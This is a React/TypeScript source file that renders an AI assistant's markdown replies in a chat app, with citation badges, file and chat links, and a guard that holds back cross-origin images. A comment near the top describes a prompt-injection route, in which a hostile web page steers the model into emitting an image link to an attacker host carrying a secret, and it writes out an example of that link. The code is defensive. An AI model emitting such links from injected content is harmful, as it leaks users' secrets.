import { resolveWorkfileLink } from "./workfile-link";

import {
  cloneElement,
  createContext,
  createElement,
  isValidElement,
  useContext,
  useState,
  type ReactElement,
  type ReactNode,
} from "react";
import { FileText, ImageOff } from "lucide-react";
import { useTranslations } from "next-intl";
import { MessageResponse } from "@sourceweft/ui-web/components/ai-elements/message";
import { LoadingDots } from "@sourceweft/ui-web/components/ui/loading-dots";
import { cn } from "@sourceweft/ui-web/lib/utils";
import { apiBaseUrl } from "../../../../../lib/api-base-url";
import { resolveMessageAssetUrl } from "./message-assets";
import { shouldShowPossibleEvidence } from "./message-evidence";
import type { CitationRecord } from "./types";

type Translate = ReturnType<typeof useTranslations>;

const CITATION_PATTERN =
  /[[【]\u200B?citation:\s*([\w:-]+(?:\s*,\s*[\w:-]+)*)\s*\u200B?[\]】]/g;
const WORKFILE_PATH_PATTERN = /\/files\/[^\s`"'<>()[\]{}，。！？；：、]+/g;
const WORKFILE_TRAILING_PUNCTUATION_PATTERN = /[.,!?;:]+$/;
// A past chat named by its bare path, which is how a model often writes the link
// `chat_search` gave it. Only a whole path counts: not the tail of a longer
// address, and not a route below a chat.
const CHAT_PATH_PATTERN =
  /(?<![\w./-])\/dashboard\/chat\/[\w-]+(?![\w/-]|\.\w)/g;

/**
 * True inside a chat that has used (or has bound) a browser. Set by the message
 * list; defaults off everywhere else. When on, the assistant markdown must not
 * auto-load cross-origin images — a model fed a hostile page can be steered into
 * emitting `![](https://attacker/leak?secret)`, and letting the browser fetch it
 * on render is a zero-click exfiltration channel (Issue #810, I3).
 */
export const RemoteImageGuardContext = createContext(false);

function safeOrigin(value: string | undefined, base?: string): string | null {
  if (typeof value !== "string" || value.length === 0) return null;
  try {
    return new URL(value, base).origin;
  } catch {
    return null;
  }
}

/**
 * Whether a resolved image URL would reach a foreign host. Inline data/blob URLs
 * never hit the network; same page-origin and the SourceWeft API origin (the
 * asset proxy, `/v1/...` and artifact files all resolve there) are trusted. An
 * unparseable or relative-only value is treated as local and never blocked.
 */
function isRemoteImageSrc(resolved: unknown): boolean {
  if (typeof resolved !== "string" || resolved.length === 0) return false;
  const lower = resolved.trimStart().toLowerCase();
  if (lower.startsWith("data:") || lower.startsWith("blob:")) return false;
  const pageHref =
    typeof window !== "undefined" ? window.location.href : undefined;
  let url: URL;
  try {
    url = new URL(resolved, pageHref);
  } catch {
    return false;
  }
  if (url.protocol !== "http:" && url.protocol !== "https:") return false;
  const pageOrigin =
    typeof window !== "undefined" ? window.location.origin : null;
  if (pageOrigin && url.origin === pageOrigin) return false;
  const apiOrigin = safeOrigin(apiBaseUrl, pageHref);
  if (apiOrigin && url.origin === apiOrigin) return false;
  return true;
}

function hostOf(resolved: unknown): string {
  if (typeof resolved !== "string" || resolved.length === 0) return "";
  try {
    return new URL(
      resolved,
      typeof window !== "undefined" ? window.location.href : undefined,
    ).hostname;
  } catch {
    return "";
  }
}

const MARKDOWN_IMAGE_CLASS =
  "my-3 max-h-[520px] max-w-full rounded-lg border border-border bg-muted/20 object-contain shadow-sm";

/**
 * A markdown image. In a browser chat a cross-origin image renders as an inline
 * placeholder naming its host with a "load image" control, so the fetch happens
 * only on the reader's click. Same-origin/SourceWeft-hosted and inline images
 * load immediately, as does every image in a chat that never touched a browser.
 */
export function MarkdownImage({
  alt,
  className,
  src,
  ...props
}: {
  alt?: string;
  className?: string;
  src?: string | Blob;
}) {
  const block = useContext(RemoteImageGuardContext);
  const t = useTranslations("dashboardChatCanvas");
  const [revealed, setRevealed] = useState(false);
  const resolved = resolveMessageAssetUrl(src);
  const imageClassName = cn(MARKDOWN_IMAGE_CLASS, className);

  if (block && !revealed && isRemoteImageSrc(resolved)) {
    return (
      <span className="my-3 inline-flex max-w-full flex-wrap items-center gap-2 rounded-lg border border-dashed border-border bg-muted/20 px-3 py-2 text-xs text-muted-foreground">
        <ImageOff className="size-3.5 shrink-0" aria-hidden="true" />
        <span className="min-w-0 break-all">
          {t("messageResponse.remoteImageBlocked", { host: hostOf(resolved) })}
        </span>
        <button
          className="shrink-0 rounded-md border border-border px-2 py-0.5 font-medium text-foreground hover:bg-muted"
          onClick={() => setRevealed(true)}
          type="button"
        >
          {t("messageResponse.loadImage")}
        </button>
      </span>
    );
  }

  return createElement("img", {
    ...props,
    alt: alt ?? "",
    className: imageClassName,
    loading: "lazy",
    src: resolved,
  });
}

function splitCitationIds(value: string) {
  return value
    .split(",")
    .map((item) => item.trim())
    .filter((item) => item.length > 0);
}

function resolveCitationFromId(input: {
  citationByChunkId: Map<string, CitationRecord>;
  citationByKey: Map<string, CitationRecord>;
  id: string;
}) {
  return (
    input.citationByKey.get(input.id) ?? input.citationByChunkId.get(input.id)
  );
}

function getCitationLabel(
  citation: CitationRecord | undefined,
  fallback: string,
  t: Translate,
) {
  return (
    citation?.sourceTitle?.trim() ||
    (citation
      ? t("messageResponse.source")
      : fallback || t("messageResponse.source"))
  );
}

function CitationBadge({
  citation,
  label,
  onCitationClick,
}: {
  citation?: CitationRecord;
  label: string;
  onCitationClick?: (citation: CitationRecord) => void;
}) {
  const t = useTranslations("dashboardChatCanvas");
  const unverified = citation?.support === "weak";
  const title =
    citation?.excerpt ?? t("messageResponse.citationTitle", { label });
  return (
    <button
      className={cn(
        "mx-0.5 inline-flex max-w-[14rem] cursor-pointer items-center justify-center rounded-full bg-primary/10 px-1.5 py-0.5 align-baseline text-[11px] font-medium leading-none text-primary transition-colors hover:bg-primary/15",
        !citation &&
          "cursor-default bg-muted text-muted-foreground hover:bg-muted",
        unverified && "ring-1 ring-amber-500/60",
      )}
      disabled={!citation}
      onClick={() => {
        if (citation) {
          onCitationClick?.(citation);
        }
      }}
      title={
        unverified
          ? `${title}\n${t("messageResponse.citationUnverified")}`
          : title
      }
      type="button"
    >
      <span className="min-w-0 truncate">{label}</span>
    </button>
  );
}

function makeCitationNode(input: {
  citationByChunkId: Map<string, CitationRecord>;
  citationByKey: Map<string, CitationRecord>;
  id: string;
  instanceIndex: number;
  onCitationClick?: (citation: CitationRecord) => void;
  t: Translate;
}) {
  const citation = resolveCitationFromId(input);
  const label = getCitationLabel(citation, input.id, input.t);

  return (
    <CitationBadge
      citation={citation}
      key={`citation-${input.id}-${input.instanceIndex}`}
      label={label}
      onCitationClick={input.onCitationClick}
    />
  );
}

function WorkfilePathLink({
  onWorkfileClick,
  path,
  children,
}: {
  children?: ReactNode;
  onWorkfileClick?: (path: string) => void;
  path: string;
}) {
  const t = useTranslations("dashboardChatCanvas");
  return (
    <button
      className="inline cursor-pointer bg-transparent p-0 align-baseline font-medium text-primary underline decoration-primary/35 underline-offset-2 transition-colors hover:decoration-primary focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-ring"
      onClick={() => onWorkfileClick?.(path)}
      title={t("common.openPreview", { value: path })}
      type="button"
    >
      {children ?? path}
    </button>
  );
}

function parseCitationText(input: {
  citationByChunkId: Map<string, CitationRecord>;
  citationByKey: Map<string, CitationRecord>;
  onCitationClick?: (citation: CitationRecord) => void;
  onWorkfileClick?: (path: string) => void;
  text: string;
  t: Translate;
}) {
  const parts: ReactNode[] = [];
  let lastIndex = 0;
  let instanceIndex = 0;

  CITATION_PATTERN.lastIndex = 0;
  let match: RegExpExecArray | null;
  while ((match = CITATION_PATTERN.exec(input.text)) !== null) {
    if (match.index > lastIndex) {
      parts.push(input.text.slice(lastIndex, match.index));
    }

    for (const id of splitCitationIds(match[1] ?? "")) {
      parts.push(
        makeCitationNode({
          citationByChunkId: input.citationByChunkId,
          citationByKey: input.citationByKey,
          id,
          instanceIndex: instanceIndex++,
          onCitationClick: input.onCitationClick,
          t: input.t,
        }),
      );
    }

    lastIndex = match.index + match[0].length;
  }

  if (lastIndex < input.text.length) {
    parts.push(input.text.slice(lastIndex));
  }

  return parts.length > 0 ? parts : [input.text];
}

function parseWorkfilePaths(input: {
  children: ReactNode[];
  onWorkfileClick?: (path: string) => void;
}) {
  if (!input.onWorkfileClick) {
    return input.children;
  }

  return input.children.flatMap((child, childIndex) => {
    if (typeof child !== "string") {
      return [child];
    }

    const parts: ReactNode[] = [];
    let lastIndex = 0;
    WORKFILE_PATH_PATTERN.lastIndex = 0;
    let match: RegExpExecArray | null;

    while ((match = WORKFILE_PATH_PATTERN.exec(child)) !== null) {
      const rawPath = match[0];
      const path = rawPath.replace(WORKFILE_TRAILING_PUNCTUATION_PATTERN, "");
      if (!path || path === "/files/") {
        continue;
      }

      if (match.index > lastIndex) {
        parts.push(child.slice(lastIndex, match.index));
      }

      parts.push(
        <WorkfilePathLink
          key={`workfile-${childIndex}-${match.index}`}
          onWorkfileClick={input.onWorkfileClick}
          path={path}
        />,
      );

      const consumedIndex = match.index + path.length;
      if (consumedIndex < match.index + rawPath.length) {
        parts.push(child.slice(consumedIndex, match.index + rawPath.length));
      }
      lastIndex = match.index + rawPath.length;
    }

    if (lastIndex < child.length) {
      parts.push(child.slice(lastIndex));
    }

    return parts.length > 0 ? parts : [child];
  });
}

function parseChatPaths(children: ReactNode[]) {
  return children.flatMap((child, childIndex) => {
    if (typeof child !== "string") {
      return [child];
    }

    const parts: ReactNode[] = [];
    let lastIndex = 0;
    for (const match of child.matchAll(CHAT_PATH_PATTERN)) {
      if (match.index > lastIndex) {
        parts.push(child.slice(lastIndex, match.index));
      }
      parts.push(
        <a
          className="font-medium text-primary underline decoration-primary/35 underline-offset-2 hover:decoration-primary"
          href={match[0]}
          key={`chat-${childIndex}-${match.index}`}
        >
          {match[0]}
        </a>,
      );
      lastIndex = match.index + match[0].length;
    }

    if (lastIndex < child.length) {
      parts.push(child.slice(lastIndex));
    }

    return parts.length > 0 ? parts : [child];
  });
}

function processMessageChildren(input: {
  children: ReactNode;
  citationByChunkId: Map<string, CitationRecord>;
  citationByKey: Map<string, CitationRecord>;
  onCitationClick?: (citation: CitationRecord) => void;
  onWorkfileClick?: (path: string) => void;
  t: Translate;
  /** Inside a Markdown link, where another link must not be made. */
  insideLink?: boolean;
}): ReactNode {
  if (typeof input.children === "string") {
    const parts = parseWorkfilePaths({
      children: parseCitationText({
        citationByChunkId: input.citationByChunkId,
        citationByKey: input.citationByKey,
        onCitationClick: input.onCitationClick,
        onWorkfileClick: input.onWorkfileClick,
        text: input.children,
        t: input.t,
      }),
      onWorkfileClick: input.onWorkfileClick,
    });
    return input.insideLink ? parts : parseChatPaths(parts);
  }

  if (Array.isArray(input.children)) {
    return input.children.map((child, index) => (
      <span key={index}>
        {processMessageChildren({
          ...input,
          children: child,
        })}
      </span>
    ));
  }

  if (isValidElement(input.children)) {
    const child = input.children as ReactElement<{
      children?: ReactNode;
      href?: unknown;
    }>;
    if (child.type === "code" || child.type === "pre" || child.type === "a") {
      return child;
    }
    return cloneElement(child, {
      children: processMessageChildren({
        ...input,
        children: child.props.children,
        insideLink: input.insideLink || typeof child.props.href === "string",
      }),
    });
  }

  return input.children;
}

export function CitationAwareMessageResponse({
  availableCitations,
  citations,
  className,
  children,
  onCitationClick,
  onWorkfileClick,
  showLoading = false,
}: {
  availableCitations?: CitationRecord[];
  citations: CitationRecord[] | undefined;
  className?: string;
  children: string;
  onCitationClick?: (citation: CitationRecord) => void;
  onWorkfileClick?: (path: string) => void;
  showLoading?: boolean;
}) {
  const t = useTranslations("dashboardChatCanvas");
  const citationByKey = new Map(
    (citations ?? []).map((citation) => [citation.citation, citation]),
  );
  const citationByChunkId = new Map(
    (citations ?? []).map((citation) => [citation.chunkId, citation]),
  );
  const hasInlineCitationMarkers = (() => {
    CITATION_PATTERN.lastIndex = 0;
    return CITATION_PATTERN.test(children);
  })();
  const possibleEvidence = shouldShowPossibleEvidence({
    availableCitations,
    citations,
    hasInlineCitationMarkers,
    showLoading,
  })
    ? (availableCitations ?? [])
    : [];
  const textComponent = ({
    children: nodeChildren,
  }: {
    children?: ReactNode;
  }) => (
    <>
      {processMessageChildren({
        children: nodeChildren,
        citationByChunkId,
        citationByKey,
        onCitationClick,
        onWorkfileClick,
        t,
      })}
    </>
  );

  const paragraphComponent = ({
    children: nodeChildren,
  }: {
    children?: ReactNode;
  }) => createElement("p", null, textComponent({ children: nodeChildren }));
  const listItemComponent = ({
    children: nodeChildren,
  }: {
    children?: ReactNode;
  }) => createElement("li", null, textComponent({ children: nodeChildren }));
  const strongComponent = ({
    children: nodeChildren,
  }: {
    children?: ReactNode;
  }) =>
    createElement("strong", null, textComponent({ children: nodeChildren }));
  const emphasisComponent = ({
    children: nodeChildren,
  }: {
    children?: ReactNode;
  }) => createElement("em", null, textComponent({ children: nodeChildren }));
  const blockquoteComponent = ({
    children: nodeChildren,
  }: {
    children?: ReactNode;
  }) =>
    createElement(
      "blockquote",
      null,
      textComponent({ children: nodeChildren }),
    );
  const h1Component = ({ children: nodeChildren }: { children?: ReactNode }) =>
    createElement("h1", null, textComponent({ children: nodeChildren }));
  const h2Component = ({ children: nodeChildren }: { children?: ReactNode }) =>
    createElement("h2", null, textComponent({ children: nodeChildren }));
  const h3Component = ({ children: nodeChildren }: { children?: ReactNode }) =>
    createElement("h3", null, textComponent({ children: nodeChildren }));
  const h4Component = ({ children: nodeChildren }: { children?: ReactNode }) =>
    createElement("h4", null, textComponent({ children: nodeChildren }));
  const h5Component = ({ children: nodeChildren }: { children?: ReactNode }) =>
    createElement("h5", null, textComponent({ children: nodeChildren }));
  const h6Component = ({ children: nodeChildren }: { children?: ReactNode }) =>
    createElement("h6", null, textComponent({ children: nodeChildren }));
  const tableCellComponent = ({
    children: nodeChildren,
  }: {
    children?: ReactNode;
  }) =>
    createElement(
      "td",
      { className: "border border-border px-3 py-2 align-top" },
      textComponent({ children: nodeChildren }),
    );
  const tableHeaderComponent = ({
    children: nodeChildren,
  }: {
    children?: ReactNode;
  }) =>
    createElement(
      "th",
      {
        className:
          "border border-border bg-muted/40 px-3 py-2 text-left align-top font-semibold text-foreground",
      },
      textComponent({ children: nodeChildren }),
    );
  const imageComponent = (imgProps: {
    alt?: string;
    className?: string;
    src?: string;
  }) => createElement(MarkdownImage, imgProps);

  return (
    <div className={className}>
      <MessageResponse
        components={{
          a: ({ children: nodeChildren, href, ...props }) => {
            const path = resolveWorkfileLink(href);
            return path && onWorkfileClick ? (
              <WorkfilePathLink path={path} onWorkfileClick={onWorkfileClick}>
                {nodeChildren}
              </WorkfilePathLink>
            ) : (
              <a
                {...props}
                href={resolveMessageAssetUrl(href) as string | undefined}
                onClick={(event) => {
                  const sameOriginPath = resolveWorkfileLink(
                    href,
                    window.location.origin,
                  );
                  if (sameOriginPath && onWorkfileClick) {
                    event.preventDefault();
                    onWorkfileClick(sameOriginPath);
                  }
                }}
              >
                {nodeChildren}
              </a>
            );
          },
          blockquote: blockquoteComponent as never,
          em: emphasisComponent as never,
          h1: h1Component as never,
          h2: h2Component as never,
          h3: h3Component as never,
          h4: h4Component as never,
          h5: h5Component as never,
          h6: h6Component as never,
          img: imageComponent as never,
          li: listItemComponent as never,
          p: paragraphComponent as never,
          strong: strongComponent as never,
          td: tableCellComponent as never,
          th: tableHeaderComponent as never,
        }}
      >
        {children}
      </MessageResponse>
      {showLoading ? <LoadingDots /> : null}
      <PossibleEvidenceStrip
        evidence={possibleEvidence}
        onCitationClick={onCitationClick}
      />
    </div>
  );
}

function PossibleEvidenceStrip({
  evidence,
  onCitationClick,
}: {
  evidence: CitationRecord[];
  onCitationClick?: (citation: CitationRecord) => void;
}) {
  const t = useTranslations("dashboardChatCanvas");
  if (evidence.length === 0) {
    return null;
  }

  const visibleEvidence = evidence.slice(0, 4);
  const hiddenCount = evidence.length - visibleEvidence.length;

  return (
    <div className="mt-3 rounded-2xl border border-dashed bg-muted/20 px-3 py-2 text-xs text-muted-foreground">
      <div className="mb-2 flex items-center gap-1.5 font-medium text-foreground/80">
        <FileText className="size-3.5" />
        <span>{t("messageResponse.possibleEvidence")}</span>
      </div>
      <div className="flex flex-wrap gap-1.5">
        {visibleEvidence.map((citation, index) => (
          <button
            className="inline-flex max-w-[240px] items-center gap-1.5 rounded-full border border-input bg-background/80 px-2 py-1 text-left text-xs text-foreground shadow-xs transition-colors hover:border-primary/35 hover:bg-primary/5"
            key={`${citation.citation}-${citation.chunkId}`}
            onClick={() => onCitationClick?.(citation)}
            title={citation.excerpt}
            type="button"
          >
            <span className="text-[10px] font-semibold text-primary">
              {index + 1}
            </span>
            <span className="truncate">
              {citation.sourceTitle?.trim() ||
                t("messageResponse.untitledSource")}
            </span>
          </button>
        ))}
        {hiddenCount > 0 ? (
          <span className="inline-flex items-center rounded-full border border-input bg-background/80 px-2 py-1 text-xs shadow-xs">
            {t("messageResponse.moreCount", { count: hiddenCount })}
          </span>
        ) : null}
      </div>
      <p className="mt-2 leading-5">{t("messageResponse.noInlineCitations")}</p>
    </div>
  );
}
